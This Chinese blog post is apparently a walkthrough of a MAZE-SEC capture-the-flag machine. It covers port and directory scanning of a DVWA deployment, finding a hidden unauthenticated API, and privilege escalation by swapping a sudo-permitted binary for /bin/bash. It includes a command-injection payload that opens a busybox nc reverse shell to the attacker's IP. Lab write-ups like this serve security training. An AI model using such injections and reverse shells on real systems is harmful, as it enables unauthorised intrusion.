---
layout: post
title: "[MAZE-SEC]HappyBirthday靶机通关记录"
date: 2026-11-24
categories: [MAZE-SEC]
excerpt: "MAZE-SEC社区靶机HappyBirthday靶机通关记录。"
---

```
靶机：HappyBirthday
作者：群主(群:321948805)
靶机ID：834
```

一个庆祝群主生日的靶机，简单打一下。

# User

## 基础信息收集

nmap。

```bash
~$ nmap -sT -p- -sV -v 192.168.5.48
Nmap scan report for 192.168.5.48 (192.168.5.48)
Host is up (0.019s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.71 ((Debian))
MAC Address: E8:B0:C5:A2:6E:21 (Intel Corporate)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

## web信息收集

主页是apache默认页，

![ref1](/assets/images/2026-11-24-HappyBirthday-walkthrough/ref1.webp)

不过目录扫描发现很多，这里扫描看到dvwa的目录，很有可能网站部署着DVWA靶场，逐一去看看

```bash
~$ dirsearch -u http://192.168.5.48/
Target: http://192.168.5.48/

[11:38:30] Scanning: 
[11:38:30] 200 -    80B - /.dockerignore
[11:38:31] 200 -   474B - /.gitattributes
[11:38:31] 200 -    1KB - /.github/
[11:38:31] 200 -   293B - /.gitignore
[11:38:31] 403 -   317B - /.php
[11:38:33] 200 -    4KB - /about.php
[11:38:36] 200 -    7KB - /CHANGELOG.md
[11:38:37] 301 -   353B - /config  ->  http://192.168.5.48/config/
[11:38:37] 200 -    1KB - /config/
[11:38:37] 301 -   355B - /database  ->  http://192.168.5.48/database/
[11:38:37] 200 -    2KB - /database/
[11:38:37] 200 -    1KB - /Dockerfile
[11:38:37] 301 -   351B - /docs  ->  http://192.168.5.48/docs/
[11:38:37] 200 -    1KB - /docs/
[11:38:37] 200 -    2KB - /dvwa/
[11:38:38] 200 -    1KB - /favicon.ico
[11:38:39] 200 -   10KB - /index.html
[11:38:39] 302 -     0B - /index.php  ->  login.php
[11:38:39] 302 -     0B - /index.php/login/  ->  login.php
[11:38:39] 200 -    1KB - /login.php
[11:38:40] 302 -     0B - /logout.php  ->  login.php
[11:38:41] 200 -   154B - /php.ini
[11:38:41] 302 -     0B - /phpinfo.php  ->  login.php
[11:38:42] 200 -   33KB - /README.md
[11:38:42] 200 -    25B - /robots.txt
[11:38:42] 200 -   151B - /security.txt
[11:38:42] 403 -   317B - /server-status/
[11:38:42] 403 -   317B - /server-status
[11:38:44] 200 -    1KB - /tests/
[11:38:44] 301 -   352B - /tests  ->  http://192.168.5.48/tests/

Task Completed
```

先去看了php.ini和index.php，关闭了自动反斜杠转义，开启了`allow_url_fopen`和`allow_url_include`两个可能导致远程文件包含的功能（这其实就是dvwa靶场开的配置，用于文件上传）。同时index.php证明这个网站确实部署着dvwa靶场。

```ini
; This file attempts to overwrite the original php.ini file. Doesnt always work.

magic_quotes_gpc = Off
allow_url_fopen = on
allow_url_include = on
```

不难发现很多其它文件（robots.txt、Dockerfile等等）也是dvwa自带的文件，和官方仓库比对了内容也是基本一致的，故不逐一细看。不过这里的setup.php等被删了无法访问。尝试一下弱密码登录进DVWA看看，先去试了默认的5个密码，和一些常规密码，均登录失败。

Apache开启了目录遍历，从github的仓库来看DVWA有一些奇怪的目录名比如hackable、vulnerablities，这些不在扫描器字典里，但是手工访问一下可以访问。点击vulnerabilities下的每一个文件都会跳转到登录界面，但是vulnerabilities下的文件夹内的文件还是可以访问。

![ref2](/assets/images/2026-11-24-HappyBirthday-walkthrough/ref2.webp)

比如`http://192.168.5.48/vulnerabilities/authbypass/source/`

![ref3](/assets/images/2026-11-24-HappyBirthday-walkthrough/ref3.webp)

文件太多，肉眼看容易漏，让AI去帮我比对，看看能不能发现什么不同，也许是突破口。

![ref4](/assets/images/2026-11-24-HappyBirthday-walkthrough/ref4.webp)

结果验证了前面手工比对的内容基本都和官方仓库一致，大部分内容也基本一致。差点没思路了，好在过程中发现了有个openapi.yml，还在openapi.yml中发现了一个比较隐藏的api路径，`/vulnerabilities/api/v2/`，这个似乎是由gen_openapi.php动态生成的，在官方仓库的源码中没有v2这个路径。

这个openapi给了很多信息，详细描述了各个api的路径和用法，

![ref5](/assets/images/2026-11-24-HappyBirthday-walkthrough/ref5.webp)

随便测试一下，根据openapi的接口规范，构造了对echo接口的请求，发现真的可以用，没有鉴权

![ref6](/assets/images/2026-11-24-HappyBirthday-walkthrough/ref6.webp)

## api接口深入利用

这时候就要看看有没有什么高权限的接口了，一共有十个api，有一个ping接口看着像命令注入但其实不是，没有能构造的地方，得找有schema的接收输入的地方才行，很幸运测到第二个health/connectivity就中奖了。回显只有ok，但是通过延迟可以发现sleep命令确实被执行了。

![ref7](/assets/images/2026-11-24-HappyBirthday-walkthrough/ref7.webp)

反弹shell拿到user。

```json
{"target": "192.168.5.48;busybox nc 192.168.5.47 4444 -e /bin/bash;#"}
```

# Root

 拿到flag的同时，home目录下有个TuringTest，按要求把输出完全输入后给一串东西，20字符，尝试常规解码解密没有结果，可能就是某种凭证，现在还需要从www-data迁移到zmrz用户，很可能是zmrz用户的凭证。
 
```bash
./TuringTest
Turing Test
Now testing whether you are an AI.
Please enter: 303 x 817
303 x 817
aoWBNEq9K25eM0c3S0nY
```

ssh了一下zmrz真的可以，而且提权路径也比较清晰，还是利用这个TuringTest。

```bash
zmrz@HappyBirthday:~$ sudo -l
[sudo] password for zmrz: 
Matching Defaults entries for zmrz on HappyBirthday:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User zmrz may run the following commands on HappyBirthday:
    (root) /home/zmrz/TuringTest
```

替换掉TuringTest为我们自己写的脚本，然后执行sudo命令拿到root。

```bash
zmrz@HappyBirthday:~$ sudo /home/zmrz/TuringTest
root@HappyBirthday:/home/zmrz# ls
TuringTest  TuringTest.b  TuringTest.mine.bak  user.txt
root@HappyBirthday:/home/zmrz# cat TuringTest
/bin/bash
```
